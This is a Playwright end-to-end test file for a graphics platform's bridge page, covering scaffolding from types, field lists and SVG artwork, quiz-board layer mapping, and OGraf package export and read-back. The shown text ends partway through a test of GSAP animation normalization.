// covers: src/export/{noacgPackage.ts,targets/ograf*}, src/templates/types/neutralDesign.ts
// covers: src/control/ografContract.ts
//
// The /bridge page (docs/AGENT_CLI.md) and what it composes that nothing else exercises: the
// dual graphic package + the OGraf package reader (export), the neutral scaffold (templates),
// the OGraf manifest -> operator-surface adapter (control). The CLI under cli/ has its own
// package tests (CI) and `npm run bench:cli`; a change there runs no e2e spec.
// covers: {bridge.html,src/bridge/**}
// covers: src/components/wizard/import/{svgDefault.ts,fieldAutoMap.ts,stageMeasure.ts,draft.ts}
// covers: src/styles/bundled-faces.css
//
// The host document moved out of src/bridge/ (both entries load it) and took its specs along.
// covers: src/control/ografHost.ts
//
// The reason the importer refused a hand-authored ANIMATION region. It lives in blocks/ beside the
// reader it explains, but the sentence it produces is READ through the agent CLI door
// (bridgeApi.normalize) - and the `src/blocks/**` covers line selects no bridge spec, so the one
// test that pins the wording would otherwise only ever run at night.
// covers: src/blocks/animationRegion.ts
//
// The contract's §5e behaviour patterns run here from their fixture's parts. A contract edit selects
// no spec (every .md is prose to the selector); cli/test/unit.test.mjs fails until the parts match
// it, and the parts' change selects this file.
// covers: cli/test/fixtures/contract-5e/**

import { test, expect, type Page } from '@playwright/test';
import JSZip from 'jszip';
import { readFileSync } from 'node:fs';
import { graphicSaveShape } from '../api/_lib/me/graphicShape';
import { clockRowEffect } from '../src/control/matchClockWire';

// The /bridge page (docs/AGENT_CLI.md): the platform's own scaffold / validate / bench / package
// functions on `window.noacgBridge`, for the `noacg` CLI and MCP server to drive. Offline, like
// everything on it. What this pins:
//   1. the protocol handshake (channel + version) and the registry summary;
//   2. the three scaffold paths - a catalog chassis, the NEUTRAL scaffold (the type's fields,
//      machine, runtime on a plain spine), a TYPELESS graphic from a field list - each validating
//      clean through the static gate with every field id present in the markup;
//   3. the dual package: exported from the bridge, its OGraf half conformant, its `v_noacg`
//      naming the type, and the SAME bridge reading it back as the same sources - with a stale
//      generated half detected when the sources change underneath it;
//   4. normalize: an authored GSAP region becomes NoaCG keyframe data; a bare hand-crafted one is
//      not failed over editability; the SPX steps count is re-derived from the default path;
//   5. fail-closed safety: a template the share-safety screen refuses is never benched.

type Bridge = {
  hello(): Promise<{ channel: string; v: number }>;
  types(): Promise<Array<{ id: string; neutral: boolean; fields: unknown[]; events: unknown[] }>>;
  scaffold(req: unknown): Promise<{
    template: Template;
    notes: string[];
    mapping?: { behaviour: string | null; boxes: { role: string; row?: string; layer: string | null; nameIt?: string; filledBecause?: string }[]; empty: number; spare: number; filled?: number };
  }>;
  validate(t: Template, o?: { bench?: boolean }): Promise<{ ok: boolean; benchSkipped: string | null; merged: { errors: { rule: string; message: string }[]; warnings: { rule: string }[] }; readiness: { id: string; state: string }[] }>;
  normalize(t: Template): { template: Template; converted: boolean; dataRegion: boolean; note: string; stepsRewritten?: { from: string; to: string } };
  exportPackage(t: Template, o?: unknown): Promise<Uint8Array>;
  readPackage(b: Uint8Array, n: string): Promise<{ kind: string; imported: { template: Template; noacg: { type: string | null; stale: boolean } | null } | null; ograf: { errors: string[]; noacg: { type: string; source?: unknown } | null; stale: boolean } | null }>;
  inspect(i: unknown): { descriptors: unknown[]; buttons: unknown[] };
  timesCues(): true;
  compose(t: Template, state: 'off' | 'onair'): Promise<string>;
  graphicDoc(t: Template, o: { name: string }): { template: Template & { assets: { path: string; data: string }[] } };
  packEntry(t: Template, o?: { layer?: number }): Promise<Record<string, unknown>>;
  overlayPackage(pack: string): Promise<{ zipBase64: string; notices: string[] }>;
  rundownTakes(): string[];
  sheetCues(t: Template, b: Uint8Array, n: string, o?: { timed?: boolean }): Promise<{ ok: boolean; cues?: { label: string; duration?: number }[]; error?: string }>;
};
type Template = { name: string; resolution: { width: number; height: number }; type: string; html: string; css: string; js: string; fields: { field: string; ftype: string }[]; settings: Record<string, string> };
declare global {
  interface Window { noacgBridge: Bridge }
}

async function toBridge(page: Page) {
  await page.goto('/bridge');
  await page.waitForFunction(() => (window as unknown as { __noacgBridgeReady?: boolean }).__noacgBridgeReady === true);
}


test('hello speaks bridge v1 and the registry summary reads the types', async ({ page }) => {
  await toBridge(page);
  await expect(page.locator('#status')).toContainText('Bridge v1 ready');
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const hello = await b.hello();
    const types = await b.types();
    const scoreboard = types.find((t) => t.id === 'scoreboard');
    // #769: the quiz show board and the two-player score have neutral scaffolds too.
    const showTypes = types.filter((t) => t.id === 'quiz-show' || t.id === 'duel-score').map((t) => `${t.id}:${t.neutral}`);
    return { hello, count: types.length, scoreboard, showTypes, neutralCount: types.filter((t) => t.neutral).length };
  });
  expect(result.showTypes.sort()).toEqual(['duel-score:true', 'quiz-show:true']);
  expect(result.hello).toMatchObject({ channel: 'noacg-bridge', v: 1 });
  expect(result.count).toBeGreaterThanOrEqual(30);
  expect(result.scoreboard?.neutral).toBe(true);
  expect((result.scoreboard?.fields ?? []).length).toBe(4);
  expect((result.scoreboard?.events ?? []).length).toBeGreaterThan(0);
  expect(result.neutralCount).toBeGreaterThanOrEqual(20);
});

test('a spreadsheet\'s Duration comes back with its cue, and is refused to a caller that would drop it', async ({ page }) => {
  await toBridge(page);
  const read = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ fields: [{ label: 'Name', kind: 'text', value: '' }], name: 'Guest' });
    const bytes = new TextEncoder().encode('Name,Duration\nAnna,8\nBo,\n');
    return { can: b.timesCues(), takes: b.rundownTakes(), timed: await b.sheetCues(template, bytes, 'guests.csv', { timed: true }), old: await b.sheetCues(template, bytes, 'guests.csv') };
  });
  expect(read.can).toBe(true);
  // What `noacg save` asks before it sends a rundown that holds more than graphics.
  expect(read.takes).toEqual(['osc', 'http', 'midi', 'companion', 'clip', 'devices', 'sheets']);
  expect(read.timed.error).toBeUndefined();
  expect(read.timed.cues?.map((c) => [c.label, c.duration ?? null])).toEqual([['Anna', 8], ['Bo', null]]);
  expect(read.old.error).toContain('cannot set Duration');
});

test('a font or palette that does not exist is refused with the real ones, on both paths that take one', async ({ page }) => {
  await toBridge(page);
  const said = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const ask = (req: unknown) => b.scaffold(req).then(() => 'scaffolded', (e: Error) => e.message);
    const fields = [{ label: 'Name', kind: 'text', value: '' }];
    return {
      font: await ask({ type: 'lower-third', style: { fontId: 'cormorant' } }),
      palette: await ask({ fields, name: 'Guest', style: { palette: 'nope' } }),
      real: await ask({ fields, name: 'Guest', style: { palette: 'ivory', fontId: 'oswald' } }),
    };
  });
  expect(said.font).toMatch(/"cormorant" is not a font\. Use one of: .*oswald/);
  expect(said.palette).toMatch(/"nope" is not a palette\. Use one of: .*ivory/);
  expect(said.real).toBe('scaffolded');
});

test('the three scaffold paths validate clean with every field id in the markup', async ({ page }) => {
  await toBridge(page);
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const run = async (req: unknown) => {
      const { template } = await b.scaffold(req);
      const v = await b.validate(template, { bench: false });
      // The order the markup's own definition carries: what the exported package hands SPX.
      const definition = /SPXGCTemplateDefinition\s*=\s*(\{[\s\S]*?\})\s*;?\s*<\/script>/.exec(template.html)?.[1];
      const dataFields = definition ? (JSON.parse(definition) as { DataFields: { field: string; value?: string }[] }).DataFields : [];
      const written = dataFields.map((f) => f.field);
      const values = dataFields.map((f) => f.value ?? '');
      // #3200: what a file field lets an operator pick (SPX matches the extension as a substring).
      const pictures = (dataFields as { ftype?: string; extension?: string }[]).filter((f) => f.ftype === 'filelist').map((f) => f.extension);
      const saysNoPlaceholder = /no placeholder/.test(template.html);
      return { ok: v.ok, type: template.type, written, values, pictures, saysNoPlaceholder, fields: template.fields.map((f) => `${f.field}:${f.ftype}`), ids: template.fields.every((f) => new RegExp(`id="${f.field}"`).test(template.html)), errors: v.merged.errors.map((e) => e.rule), hasMachine: /"machine"\s*:/.test(template.js), drivesAccent: /machine keeps driving/.test(template.css) };
    };
    return {
      chassis: await run({ type: 'scoreboard', design: 'sb01', name: 'Chassis' }),
      neutral: await run({ type: 'scoreboard', design: 'neutral', name: 'Neutral' }),
      // #3196: the scorebug's neutral scaffold validates with its clock on the clock field.
      neutralScorebug: await run({ type: 'scorebug', design: 'neutral', name: 'Neutral bug' }),
      neutralMatchBoard: await run({ type: 'match-board', design: 'neutral', name: 'Neutral board' }),
      typeless: await run({ fields: [{ label: 'Artist', kind: 'text', value: 'Anna' }, { label: 'Song', kind: 'text', value: 'Lights' }, { label: 'Cover', kind: 'image' }, { label: 'Progress', kind: 'number', value: '42' }], name: 'Now playing' }),
      // #769: the declared order reaches the definition (the cue editor bands numbered rows), and
      // `hidden` is the undrawn holder the contract teaches, beside a select nobody has picked yet.
      interleaved: await run({ fields: [
        { label: 'Name 1', kind: 'text', value: 'Ann' }, { label: 'Points 1', kind: 'number', value: '0' },
        { label: 'Name 2', kind: 'text', value: 'Bo' }, { label: 'Points 2', kind: 'number', value: '0' },
        { label: 'Shown', kind: 'hidden', value: 'A' },
        { label: 'Pick', kind: 'select', value: '', options: [{ label: '(none)', value: '' }, { label: 'A', value: 'A' }] },
      ], name: 'Totals board' }),
      // A label may repeat; order follows the declaration, never the label.
      // ...and a value is the author's text, `$` sequences included, when the definition is rewritten.
      repeated: await run({ fields: [{ label: 'A', kind: 'text', value: "Tom $$ $& $' Jo" }, { label: 'B', kind: 'number' }, { label: 'A', kind: 'number' }], name: 'Repeated' }),
    };
  });
  for (const [name, r] of Object.entries(result)) {
    expect(r.ok, `${name}: ${r.errors.join(', ')}`).toBe(true);
    expect(r.ids, `${name}: an SPX field has no element`).toBe(true);
  }
  expect(result.chassis.type).toBe('scoreboard');
  expect(result.neutral.hasMachine, 'the neutral scaffold carries the type machine').toBe(true);
  expect(result.neutral.fields).toEqual(['f0:textfield', 'f1:number', 'f2:textfield', 'f3:number']);
  // Its comment says the machine drives the accent only where it does: the scoreboard's goal flag
  // animates it, the scorebug's machine never touches it (#3196).
  expect(result.neutral.drivesAccent).toBe(true);
  expect(result.neutralScorebug.drivesAccent).toBe(false);
  expect(result.typeless.type).toBe('blank');
  expect(result.typeless.fields).toEqual(['f0:textfield', 'f1:textfield', 'f2:filelist', 'f3:number']);
  // A picture field offers JPG photos too: "" is SPX's every-file filter, and the markup says an
  // empty picture is hidden rather than promising a placeholder the scaffold does not draw (#3200).
  expect(result.typeless.pictures).toEqual(['']);
  expect(result.typeless.saysNoPlaceholder).toBe(true);
  expect(result.interleaved.fields).toEqual(['f0:textfield', 'f2:number', 'f1:textfield', 'f3:number', 'f4:hidden', 'f5:dropdown']);
  expect(result.interleaved.written, 'the definition in the markup keeps the declared order too').toEqual(['f0', 'f2', 'f1', 'f3', 'f4', 'f5']);
  expect(result.repeated.written).toEqual(['f0', 'f1', 'f2']);
  expect(result.repeated.values[0]).toBe("Tom $$ $& $' Jo");
});

test('a drawing of the whole screen keeps its places at any size, wide and upright', async ({ page }) => {
  await toBridge(page);
  const seen = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const places: Record<string, unknown> = {};
    for (const [width, height] of [[1280, 720], [3840, 2160], [720, 1280], [2160, 3840]]) {
      // A bar over the lower left quarter, in the drawing's own px.
      const bar = `<rect id="Bar" x="${width / 10}" y="${height * 0.75}" width="${width / 2}" height="${height / 10}" fill="#123"/>`;
      const { template } = await b.scaffold({ svg: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 ${width} ${height}">${bar}</svg>`, as: 'none' });
      const frame = Object.assign(document.createElement('iframe'), { width: template.resolution.width, height: template.resolution.height, srcdoc: await b.compose(template, 'onair') });
      const loaded = new Promise((done) => frame.addEventListener('load', done, { once: true }));
      document.body.append(frame);
      await loaded;
      const { x, y, width: w, height: h } = frame.contentDocument!.querySelector('svg rect')!.getBoundingClientRect();
      places[`${width}x${height}`] = [template.resolution.width, template.resolution.height, ...[x, y, w, h].map(Math.round)];
      frame.remove();
    }
    return places;
  });
  expect(seen).toEqual({
    '1280x720': [1920, 1080, 192, 810, 960, 108],
    '3840x2160': [1920, 1080, 192, 810, 960, 108],
    '720x1280': [1080, 1920, 108, 1440, 540, 192],
    '2160x3840': [1080, 1920, 108, 1440, 540, 192],
  });
});

test('an SVG scaffold says its mapping, and --fill fills what the names left empty as the step does', async ({ page }) => {
  // #768: an agent given someone's SVG imports it through `noacg scaffold --svg` and sees no
  // pickers, so the mapping step's three answers come back as data - what each box is bound to, the
  // name that would fill an empty one, and with `fill` the step's own Fill them in. The board is
  // the one import-svg-behaviour.spec.ts presses Fill on; the two must agree pick for pick. This
  // page loads none of the studio's layout CSS (only its faces), so it also proves the measurement
  // brings its own stage.
  await toBridge(page);
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1920 1080">
  <g id="Board"><rect x="0" y="600" width="1920" height="480" fill="#111"/></g>
  <text id="Question" data-name="Question" x="120" y="700" font-family="Arial" font-size="40" fill="#fff">Which river is the longest?</text>
  <text id="Answer_x20_A" data-name="Answer A" x="120" y="800" font-family="Arial" font-size="32" fill="#fff">Kemijoki</text>
  <text id="Answer_x20_B" data-name="Answer B" x="120" y="880" font-family="Arial" font-size="32" fill="#fff">Tornionjoki</text>
  <text id="Answer_x20_C" data-name="Answer C" x="120" y="960" font-family="Arial" font-size="32" fill="#fff">Oulujoki</text>
  <text id="Answer_x20_D" data-name="Answer D" x="120" y="1040" font-family="Arial" font-size="32" fill="#fff">Iijoki</text>
  <g id="Layer_x20_7" data-name="Layer 7" display="none"><rect x="100" y="770" width="600" height="44" fill="#f6a623"/></g>
  <g id="Layer_x20_8" data-name="Layer 8" display="none"><rect x="100" y="850" width="600" height="44" fill="#2f9e5b"/></g>
  <g id="Layer_x20_9" data-name="Layer 9" display="none"><rect x="100" y="770" width="600" height="44" fill="#a8323c"/></g>
  <g id="Layer_x20_10" data-name="Layer 10" display="none"><rect x="1500" y="640" width="260" height="52" fill="#f6a623"/></g>
  <g id="Layer_x20_11" data-name="Layer 11" display="none"><rect x="1500" y="850" width="120" height="44" fill="#2f9e5b"/></g>
</svg>`;
  const result = await page.evaluate(async (markup) => {
    const b = window.noacgBridge;
    const plain = await b.scaffold({ svg: markup, fileName: 'river-quiz.svg' });
    const filled = await b.scaffold({ svg: markup, fileName: 'river-quiz.svg', fill: true });
    const v = await b.validate(filled.template, { bench: false });
    // One answer is not a quiz, and the mapping must not claim one the graphic does not run.
    const lone = await b.scaffold({ svg: markup.replace(/<text id="Answer_x20_[B-D]"[^\n]*\n/g, '') });
    const roles = (html: string) => [...html.matchAll(/data-noacg-role="([^"]+)"/g)].map((m) => m[1]).sort();
    return {
      name: plain.template.name,
      plain: plain.mapping,
      filled: filled.mapping,
      plainRoles: roles(plain.template.html),
      filledRoles: roles(filled.template.html),
      ok: v.ok,
      errors: v.merged.errors.map((e) => e.rule),
      lone: { mapping: lone.mapping, notes: lone.notes, machine: /"machine"\s*:/.test(lone.template.js) },
    };
  }, svg);

  // Named after the file, as the studio names a dropped one.
  expect(result.name).toBe('River quiz');
  // The step's own count on this board: seventeen empty boxes, five layers nothing uses.
  expect(result.plain?.behaviour).toBe('quiz');
  expect([result.plain?.empty, result.plain?.spare]).toEqual([17, 5]);
  const box = (m: typeof result.plain, role: string, row?: string) => m?.boxes.find((x) => x.role === role && x.row === row);
  expect(box(result.plain, 'Answer', 'A')?.layer).toBe('Answer A');
  expect(box(result.plain, 'selected', 'A')).toMatchObject({ layer: null, nameIt: 'Selected A' });
  expect(box(result.plain, 'Locked in')).toMatchObject({ layer: null, nameIt: 'Locked in' });
  expect(result.plainRoles).toEqual([]);

  // The fill: pick for pick what the step's press chooses, with its reason, and built in.
  expect(result.filled?.filled).toBe(3);
  expect(box(result.filled, 'wrong', 'A')).toMatchObject({ layer: 'Layer 9' });
  expect(box(result.filled, 'wrong', 'A')?.filledBecause).toContain('the red drawing on row A');
  expect(box(result.filled, 'selected', 'A')).toMatchObject({ layer: 'Layer 7' });
  expect(box(result.filled, 'correct', 'B')?.filledBecause).toContain('the green drawing on row B');
  expect(box(result.filled, 'Locked in')?.layer).toBeNull();
  expect(result.filledRoles).toEqual(['answer.correct/B', 'answer.selected/A', 'answer.wrong/A']);
  expect(result.ok, result.errors.join(', ')).toBe(true);

  expect(result.lone.mapping?.behaviour).toBeNull();
  expect(result.lone.machine).toBe(false);
  expect(result.lone.notes.join(' ')).toContain('Plain artwork');
  expect(result.lone.notes.join(' ')).not.toContain('the graphic works');
});

test('an SVG scaffold says when nobody can change a word in it', async ({ page }) => {
  // Words drawn as shapes, or inside a picture, import as artwork with no operator field. The note
  // tells an agent how to make them fields; text kept as drawn with `static:` is a choice, not a gap.
  await toBridge(page);
  const notes = await page.evaluate(async () => {
    const svg = (inner: string) =>
      `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1920 1080"><rect x="100" y="850" width="700" height="90" fill="#123"/>${inner}</svg>`;
    const text = (id: string) => `<text id="${id}" x="130" y="910" font-family="Arial" font-size="44" fill="#fff">Ella Marttinen</text>`;
    const of = async (inner: string) => (await window.noacgBridge.scaffold({ svg: svg(inner), fileName: 'strap.svg' })).notes.join(' ');
    return {
      shapes: await of('<path id="Words" d="M130 870h20v50h-20z" fill="#fff"/>'),
      unseen: await of(`<defs>${text('Old')}</defs><g display="none">${text('Draft')}</g><path id="Words" d="M130 870h20v50h-20z" fill="#fff"/>`),
      live: await of(text('Name')),
      kept: await of(text('static:Name')),
      choice: await of(['Live', 'Replay'].map((one) => `<g id="choice:Status/${one}" display="none">${text(`${one} words`)}</g>`).join('')),
    };
  });
  const gap = 'the SVG has no text layers';
  expect(notes.shapes).toContain('Operator fields: none.');
  expect(notes.shapes).toContain(gap);
  expect(notes.unseen, 'text that nobody sees is no text to change').toContain(gap);
  expect(notes.live).not.toContain(gap);
  expect(notes.kept).toContain('Operator fields: none.');
  expect(notes.kept).not.toContain(gap);
  expect(notes.choice).toContain('Operator fields: Status.');
  expect(notes.choice, 'the words of a choice change with it').not.toContain(gap);
});

test('an SVG scaffold measures a board set in a bundled face in that face, as the studio does', async ({ page }) => {
  // #3023: the bridge page declared none of the studio's bundled faces, so text set in Oswald was
  // measured in a fallback, and --fill picked a drawing the studio's press does not. The board is
  // the one import-svg-behaviour.spec.ts ("Fill them in measures the board in the bundled face")
  // presses Fill on, and these are the studio's answers: Layer 7 is right of row A's words in
  // Oswald, so it is no row's look and fills the lock as the one drawing left.
  await toBridge(page);
  const svg = readFileSync(new URL('./fixtures/oswald-quiz-board.svg', import.meta.url), 'utf8');
  const result = await page.evaluate(async (markup) => {
    const b = window.noacgBridge;
    const plain = await b.scaffold({ svg: markup, fileName: 'oswald.svg' });
    const filled = await b.scaffold({ svg: markup, fileName: 'oswald.svg', fill: true });
    return { plain: plain.mapping, filled: filled.mapping };
  }, svg);
  expect([result.plain?.empty, result.plain?.spare]).toEqual([17, 2]);
  const box = (role: string, row?: string) => result.filled?.boxes.find((x) => x.role === role && x.row === row);
  expect(result.filled?.filled).toBe(2);
  expect(box('correct', 'B')).toMatchObject({ layer: 'Layer 8' });
  expect(box('Locked in')).toMatchObject({ layer: 'Layer 7' });
  expect(box('selected', 'A')?.layer).toBeNull();
});

test('a dual package round-trips through the bridge and reports a stale generated half', async ({ page }) => {
  await toBridge(page);
  // Export from the page, read back THROUGH the page (the same importer the Import door uses).
  const exported = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'scoreboard', design: 'neutral', name: 'Round trip' });
    const bytes = await b.exportPackage(template);
    let bin = '';
    for (let i = 0; i < bytes.length; i += 0x8000) bin += String.fromCharCode(...bytes.subarray(i, i + 0x8000));
    return { base64: btoa(bin), css: template.css, js: template.js, fieldCount: template.fields.length };
  });
  const zip = await JSZip.loadAsync(Buffer.from(exported.base64, 'base64'));
  const names = Object.keys(zip.files).filter((n) => !zip.files[n].dir);
  expect(names.some((n) => /\/round_trip\.html$/.test(n)), `no html source in ${names.join(', ')}`).toBe(true);
  expect(names.some((n) => /\/round_trip\.ograf\.json$/.test(n))).toBe(true);
  expect(names.some((n) => /\/graphic\.mjs$/.test(n))).toBe(true);
  expect(names.some((n) => /\/js\/gsap\.min\.js$/.test(n))).toBe(true);
  expect(names.some((n) => /\/lib\/gsap\.min\.js$/.test(n)), 'the dual package shares ONE gsap copy').toBe(false);
  const manifest = JSON.parse(await zip.file(names.find((n) => n.endsWith('.ograf.json'))!)!.async('string'));
  expect(manifest.v_noacg).toMatchObject({ format: 'noacg-graphic', version: 1, type: 'scoreboard', source: { html: 'round_trip.html', css: 'css/template.css', js: 'js/template.js' } });
  expect(typeof manifest.v_noacg.sourceHash).toBe('string');

  // As Creator's file for OGraf has it: the manifest is called after the graphic, for the person who reads it (#5280).
  const manifestPath = names.find((n) => n.endsWith('.ograf.json'))!;
  const renamed = await JSZip.loadAsync(Buffer.from(exported.base64, 'base64'));
  renamed.remove(manifestPath);
  renamed.file(manifestPath.replace('round_trip.ograf', 'Round trip.ograf'), await zip.file(manifestPath)!.async('string'));
  const named = await renamed.generateAsync({ type: 'base64' });

  const readBack = await page.evaluate(async (base64) => {
    const bin = atob(base64);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    const r = await window.noacgBridge.readPackage(bytes, 'round_trip.zip');
    return { kind: r.kind, name: r.imported?.template.name, description: r.imported?.template.settings.description, type: r.imported?.template.type, css: r.imported?.template.css, js: r.imported?.template.js, fields: r.imported?.template.fields.length, ografErrors: r.ograf?.errors, noacgType: r.ograf?.noacg?.type, stale: r.ograf?.stale, importStale: r.imported?.noacg?.stale };
  }, named);
  expect(readBack.kind).toBe('noacg');
  // The name given at scaffold lives in the SOURCES (<title>, the definition's description), so a
  // re-read package keeps its slug - otherwise `noacg validate` regenerates under the design's
  // own name and the folder grows a second html + manifest (2026-08-22).
  expect(readBack.name).toBe('Round trip');
  expect(readBack.description).toBe('Round trip');
  expect(readBack.type).toBe('scoreboard');
  expect(readBack.ografErrors).toEqual([]);
  expect(readBack.noacgType).toBe('scoreboard');
  expect(readBack.stale).toBe(false);
  expect(readBack.importStale).toBe(false);
  expect(readBack.fields).toBe(exported.fieldCount);
  expect(readBack.css?.trim()).toBe(exported.css.trim());
  expect(readBack.js?.trim()).toBe(exported.js.trim());

  // Edit a source underneath the generated half -> stale, honestly reported, never refused.
  const cssPath = names.find((n) => n.endsWith('css/template.css'))!;
  zip.file(cssPath, `${await zip.file(cssPath)!.async('string')}\n/* edited by hand */\n`);
  const edited = await zip.generateAsync({ type: 'base64' });
  const stale = await page.evaluate(async (base64) => {
    const bin = atob(base64);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    const r = await window.noacgBridge.readPackage(bytes, 'round_trip.zip');
    return { kind: r.kind, stale: r.ograf?.stale, importStale: r.imported?.noacg?.stale };
  }, edited);
  expect(stale).toEqual({ kind: 'noacg', stale: true, importStale: true });
});

test('an SVG whose pictures are too large for a record is saved with them as files, and plays and exports the same', async ({ page }) => {
  test.slow();
  await toBridge(page);
  const made = await page.evaluate(async () => {
    // Grain in WebP: the import makes only a PNG or a JPEG smaller.
    const noise = (seed: number) => {
      const c = document.createElement('canvas');
      c.width = 900; c.height = 700;
      const px = new ImageData(900, 700);
      for (let i = 0; i < px.data.length; i++) {
        seed = (Math.imul(seed, 1103515245) + 12345) & 0x7fffffff;
        px.data[i] = i % 4 === 3 ? 255 : (seed >> 16) & 255;
      }
      c.getContext('2d')!.putImageData(px, 0, 0);
      return c.toDataURL('image/webp', 1);
    };
    const image = (id: string, x: number, seed: number) => `<image id="${id}" x="${x}" y="100" width="450" height="350" href="${noise(seed)}"/>`;
    const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="1920" height="1080" viewBox="0 0 1920 1080">${image('f:Photo', 100, 1)}${image('Side', 700, 2)}${image('Back', 1300, 3)}`
      + '<rect x="100" y="800" width="900" height="120" fill="#123"/><text id="Name" x="130" y="880" font-size="60" fill="#fff">Anna</text></svg>';
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ svg, fileName: 'pictures.svg' });
    const small = (await b.scaffold({ svg: svg.replace(/href="[^"]*"/g, 'href="data:image/gif;base64,R0lGODlhAQABAAAAACw="'), fileName: 'small.svg' })).template;
    return { template, doc: b.graphicDoc(template, { name: 'Pictures' }), valid: (await b.validate(template, { bench: false })).ok, small, smallDoc: b.graphicDoc(small, { name: 'Small' }) };
  });
  expect(made.valid).toBe(true);
  expect(made.template.html.length, 'over the record limit as written').toBeGreaterThan(1_500_000);
  expect(graphicSaveShape({ ...made.doc, template: made.template })).toMatchObject({ ok: false });
  expect(made.smallDoc.template, 'a graphic within the limit is recorded as it is').toEqual(made.small);

  const files = made.doc.template.assets;
  expect(files.length).toBeGreaterThan(1);
  // The record's files may be too many for one request; the command line then stores them first.
  const stored = { ...made.doc, template: { ...made.doc.template, assets: files.map((a) => ({ ...a, data: 'stored' })) } };
  expect(graphicSaveShape(stored, (data) => data === 'stored')).toMatchObject({ ok: true });

  await page.goto('/app');
  const after = await page.evaluate(async ({ plain, saved }) => {
    const { graphicSpec } = await __noacgImport('/src/control/hostedControl.ts');
    const { composeDocument } = await __noacgImport('/src/preview/composeDocument.ts');
    const { externalizeAssets, rehydrateAssets } = await __noacgImport('/src/backend/assets.ts');
    const { EXPORT_TARGETS } = await __noacgImport('/src/export/registry.ts');
    const bucket = new Map<string, string>();
    const cloud = await rehydrateAssets(
      await externalizeAssets(saved, 'user', async (key: string, data: string) => void bucket.set(key, data)),
      async (key: string) => bucket.get(key.replace(/^spx-storage:/, ''))!,
    );
    const spec = (template: unknown) => graphicSpec({ name: 'Pictures' }, template);
    const same = (a: unknown, b: unknown) => JSON.stringify(a) === JSON.stringify(b);
    // The same document but for the table of files by name, which only a graphic with files has.
    const drawn = (template: unknown) => composeDocument(template).replace(/<script id="spx-preview-assets">[\s\S]*?<\/script>/, '').replace(/\n+/g, '\n');
    const packages: Record<string, { missing: string[]; whole: boolean }> = {};
    for (const id of ['html-overlay', 'spx', 'ograf']) {
      const zip = await EXPORT_TARGETS.find((t: { id: string }) => t.id === id)!.build(cloud, { sampleData: {} });
      const names = Object.keys(zip.files);
      const inside = saved.assets.map((a: { path: string; data: string }) => ({ ...a, payload: a.data.split(',')[1] }));
      const texts = (await Promise.all(names.filter((n) => /\.html$/.test(n)).map((n) => zip.files[n].async('string')))).join('\n');
      const whole = await Promise.all(inside.map(async (a: { path: string; payload: string; data: string }) => {
        const file = names.find((n) => n.endsWith(a.path));
        return file ? (await zip.files[file].async('base64')) === a.payload : texts.includes(a.data);
      }));
      packages[id] = { missing: inside.filter((_: unknown, i: number) => !whole[i]).map((a: { path: string }) => a.path), whole: whole.every(Boolean) };
    }
    return {
      cloudSame: same(cloud, saved),
      samePublished: same(await spec(plain), await spec(cloud)),
      sameDrawn: drawn(cloud) === drawn(plain),
      packages,
    };
  }, { plain: made.template, saved: made.doc.template });
  expect(after.cloudSame).toBe(true);
  expect(after.samePublished, 'a publish sends the same graphic').toBe(true);
  expect(after.sameDrawn, 'the preview draws the same document').toBe(true);
  for (const [id, found] of Object.entries(after.packages)) expect(found, id).toEqual({ missing: [], whole: true });

  // The drawn picture comes back when a chosen one is cleared.
  const drawn = await page.evaluate(async ({ saved, field }) => {
    const { composeDocument } = await __noacgImport('/src/preview/composeDocument.ts');
    const frame = document.createElement('iframe');
    frame.srcdoc = composeDocument(saved);
    await new Promise((done) => { frame.onload = done; document.body.append(frame); });
    const win = frame.contentWindow as unknown as { update(d: string): void; document: Document };
    const href = () => win.document.getElementById(field)!.getAttribute('href')!;
    const before = href();
    win.update(JSON.stringify({ [field]: 'data:image/gif;base64,R0lGODlhAQABAAAAACw=' }));
    const chosen = href();
    win.update(JSON.stringify({ [field]: '' }));
    return { back: href() === before, changed: chosen !== before, isData: before.startsWith('data:image/') };
  }, { saved: made.doc.template, field: made.template.fields.find((f) => f.ftype === 'filelist')!.field });
  expect(drawn).toEqual({ back: true, changed: true, isData: true });
});

test('normalize converts an authored GSAP region to keyframe data; a bare region is not failed over editability', async ({ page }) => {
  test.setTimeout(90_000);
  await toBridge(page);
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'lower-third', design: 'neutral' });
    const region = `/* == ANIMATION (generated — the Animation panel rewrites this block) == */
var animSpeed = 1;
var easeIn = 'power3.out';
var easeOut = 'power2.in';
function buildInTimeline() {
  var tl = gsap.timeline({ defaults: { ease: easeIn } });
  tl.set('.lower-third', { opacity: 1 });
  tl.fromTo('.lower-third-box', { xPercent: -100, opacity: 0 }, { xPercent: 0, opacity: 1, duration: 0.6 / animSpeed });
  tl.fromTo('.lower-third-mask > span', { yPercent: 110 }, { yPercent: 0, duration: 0.5 / animSpeed, stagger: 0.08 / animSpeed }, '-=0.3');
  return tl;
}
function buildOutTimeline() {
  var tl = gsap.timeline({ defaults: { ease: easeOut } });
  tl.to('.lower-third-mask > span', { yPercent: -110, duration: 0.3 / animSpeed, stagger: 0.05 / animSpeed });
  tl.to('.lower-third-box', { xPercent: -100, opacity: 0, duration: 0.4 / animSpeed }, '-=0.1');
  tl.set('.lower-third', { opacity: 0 });
  return tl;
}
/* == END ANIMATION == */`;
    const authored = { ...template, js: template.js.replace(/\/\* == ANIMATION[\s\S]*?== END ANIMATION == \*\//, region) };
    const n = b.normalize(authored);
    const v = await b.validate(n.template, { bench: true });
